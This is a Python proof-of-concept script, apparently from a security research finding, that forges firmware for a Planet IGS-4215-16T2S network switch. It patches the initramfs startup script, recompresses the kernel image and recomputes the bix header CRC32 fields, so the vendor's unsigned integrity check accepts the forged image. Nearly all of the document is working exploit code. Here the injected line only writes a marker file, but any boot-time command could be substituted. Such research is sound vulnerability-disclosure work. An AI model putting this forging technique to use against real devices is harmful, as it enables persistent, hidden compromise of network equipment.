#!/usr/bin/env python3
"""B11-22: forge a Planet IGS-4215-16T2S firmware image that the vendor updater accepts.

Starting from the vendor image, the initramfs script /etc/rc (inside the gzip CPIO that is embedded in the
gzip kernel image "vmlinux_org.bin") gets one extra line, everything is re-compressed and the 64-byte bix
header is fixed up with plain zlib.crc32 - there is no key or signature anywhere.

  evil.bix          payload modified, magic + both CRC32 fields recomputed        -> accepted by the vendor check
  evil_badcrc.bix   same payload, CRC fields left at the vendor values            -> rejected (0x2e, "Image CRC32 Error")
  evil_badmagic.bix vendor payload, magic 0x83800001, CRCs consistent             -> rejected (0x2f, "Image Signature Error")

The inner (initramfs) gzip stream is kept within the byte length of the vendor stream so that the kernel's
link-time __initramfs_end bound (Linux 2.6.19 feeds only __initramfs_end-__initramfs_start bytes to inflate)
still covers the whole archive.

usage: forge_fw.py <vendor.bix> <outdir>
"""
import gzip, hashlib, os, struct, sys, zlib

MARKER = b'\necho "B11-22 FORGED FIRMWARE" > /etc/forged_marker\n'
MARKER_OFF = len("#!/bin/sh\n")                 # first line of the script
INITRAMFS_OFF = 0x285000
HDR = 64


def gzip_stream(raw, header):
    """Re-create a gzip stream for `raw` with the vendor header fields (FLG/FNAME/mtime/XFL/OS)."""
    assert header[:3] == b"\x1f\x8b\x08" and not header[3] & 0x17   # only FNAME may be set (no FEXTRA/FHCRC/FCOMMENT)
    tail = b""
    if header[3] & 8:                           # FNAME: keep the stored original file name ("vmlinux_org.bin")
        tail = header[10:header.index(b"\0", 10) + 1]
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    body = co.compress(raw) + co.flush()
    return header[:10] + tail + body + struct.pack("<II", zlib.crc32(raw) & 0xFFFFFFFF, len(raw) & 0xFFFFFFFF)


def split_gzip(buf):
    """Return (header_bytes, raw, trailing_bytes) of the gzip stream that starts at buf[0]."""
    z = zlib.decompressobj(31)
    raw = z.decompress(buf)
    used = len(buf) - len(z.unused_data)
    return buf[:64], raw, buf[used:]                 # 64 > 10-byte header + longest FNAME


def patch_cpio(cpio):
    """Insert MARKER into /etc/rc inside a newc CPIO archive, keeping every other entry."""
    out, off, done = bytearray(), 0, False
    while off + 110 <= len(cpio):
        assert cpio[off:off + 6] == b"070701"
        hdr = bytearray(cpio[off:off + 110])
        f = lambda i: int(hdr[6 + 8 * i:14 + 8 * i], 16)
        size, namesize = f(6), f(11)
        name = bytes(cpio[off + 110:off + 110 + namesize])
        off = (off + 110 + namesize + 3) & ~3
        data = bytes(cpio[off:off + size])
        off = (off + size + 3) & ~3
        if name.startswith(b"TRAILER!!!"):
            break
        if name in (b"etc/rc\0", b"/etc/rc\0"):      # this image stores absolute member names
            assert data.startswith(b"#!/bin/sh\n") and not done
            data, done = data[:MARKER_OFF] + MARKER + data[MARKER_OFF:], True
            hdr[54:62] = ("%08X" % len(data)).encode()
        out += hdr + name + b"\0" * (-(110 + namesize) % 4) + data + b"\0" * (-len(data) % 4)
    assert done
    out += cpio[off - ((110 + 9 + 3) & ~3):]     # the original TRAILER record and its padding
    return bytes(out)


def fix_header(hdr, payload):
    """Recompute what the vendor sal_sys_fwImageCrc32_check() compares (magic + two CRC32s)."""
    hdr = bytearray(hdr)
    struct.pack_into(">I", hdr, 0x0C, len(payload))                      # image size
    struct.pack_into(">I", hdr, 0x18, zlib.crc32(payload) & 0xFFFFFFFF)  # data CRC32
    zeroed = bytearray(hdr)
    struct.pack_into(">I", zeroed, 4, 0)
    struct.pack_into(">I", hdr, 0x04, zlib.crc32(bytes(zeroed)) & 0xFFFFFFFF)   # header CRC32 (own field zeroed)
    return bytes(hdr)


def vendor_check(bix):
    """Python model of libsal!sal_sys_fwImageCrc32_check @0x2aae4 (0 = OK, 0x2f magic, 0x2e CRC)."""
    hdr = bytearray(bix[:HDR])
    if struct.unpack_from(">I", hdr, 0)[0] != 0x83800000:
        return 0x2f
    stored, size, dcrc = struct.unpack_from(">I", hdr, 4)[0], struct.unpack_from(">I", hdr, 12)[0], struct.unpack_from(">I", hdr, 24)[0]
    struct.pack_into(">I", hdr, 4, 0)
    if zlib.crc32(bytes(hdr)) & 0xFFFFFFFF != stored:
        return 0x2e
    return 0 if zlib.crc32(bix[HDR:HDR + size]) & 0xFFFFFFFF == dcrc else 0x2e


def main():
    src, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    bix = open(src, "rb").read()
    hdr, payload = bix[:HDR], bix[HDR:]
    ohdr, kernel, otrail = split_gzip(payload)
    assert zlib.crc32(kernel) & 0xFFFFFFFF == struct.unpack_from("<I", payload[len(payload) - 8:len(payload) - 4])[0]
    ihdr, cpio, itrail = split_gzip(kernel[INITRAMFS_OFF:])
    old_inner = len(kernel) - INITRAMFS_OFF - len(itrail)
    print("[*] vendor: payload %d bytes (gzip %r, trailing %d), kernel %d bytes; initramfs gzip stream at kernel+%#x: "
          "%d bytes (CPIO %d, trailing %d)" % (len(payload), ohdr[3:10], len(otrail), len(kernel), INITRAMFS_OFF, old_inner,
                                               len(cpio), len(itrail)))
    new_cpio = patch_cpio(cpio)
    new_inner = gzip_stream(new_cpio, ihdr)
    assert gzip.decompress(new_inner) == new_cpio
    print("[*] forged initramfs gzip stream: %d bytes (vendor %d bytes) -> %s" % (
        len(new_inner), old_inner, "fits" if len(new_inner) <= old_inner else "LONGER THAN THE VENDOR STREAM"))
    new_kernel = kernel[:INITRAMFS_OFF] + new_inner + (b"\0" * (old_inner - len(new_inner)) if len(new_inner) < old_inner else b"") + itrail
    new_payload = gzip_stream(new_kernel, ohdr)
    assert gzip.decompress(new_payload) == new_kernel
    evil = fix_header(hdr, new_payload) + new_payload
    badcrc = bytearray(evil)
    badcrc[4:8], badcrc[24:28] = hdr[4:8], hdr[24:28]               # CRC fields of the untouched vendor image
    badmagic = bytearray(fix_header(hdr, payload))
    struct.pack_into(">I", badmagic, 0, 0x83800001)
    badmagic = fix_header(bytes(badmagic), payload) + payload
    for name, blob in (("evil.bix", evil), ("evil_badcrc.bix", bytes(badcrc)), ("evil_badmagic.bix", bytes(badmagic))):
        open(os.path.join(out, name), "wb").write(blob)
        print("[+] %-18s %9d bytes  magic=%#010x  vendor-check model -> %#x  sha256=%s" % (
            name, len(blob), struct.unpack_from(">I", blob, 0)[0], vendor_check(blob), hashlib.sha256(blob).hexdigest()))
    print("[=] vendor image     %9d bytes  vendor-check model -> %#x  sha256=%s" % (len(bix), vendor_check(bix), hashlib.sha256(bix).hexdigest()))
    k2 = gzip.decompress(evil[HDR:])
    c2 = split_gzip(k2[INITRAMFS_OFF:])[1]
    print("[*] round trip: kernel prefix (0..%#x) identical to vendor: %s; initramfs CPIO from the forged image equals the "
          "patched CPIO: %s; marker line present in forged /etc/rc: %s" % (
              INITRAMFS_OFF, k2[:INITRAMFS_OFF] == kernel[:INITRAMFS_OFF], c2 == new_cpio, MARKER.strip() in new_cpio))

if __name__ == "__main__":
    main()
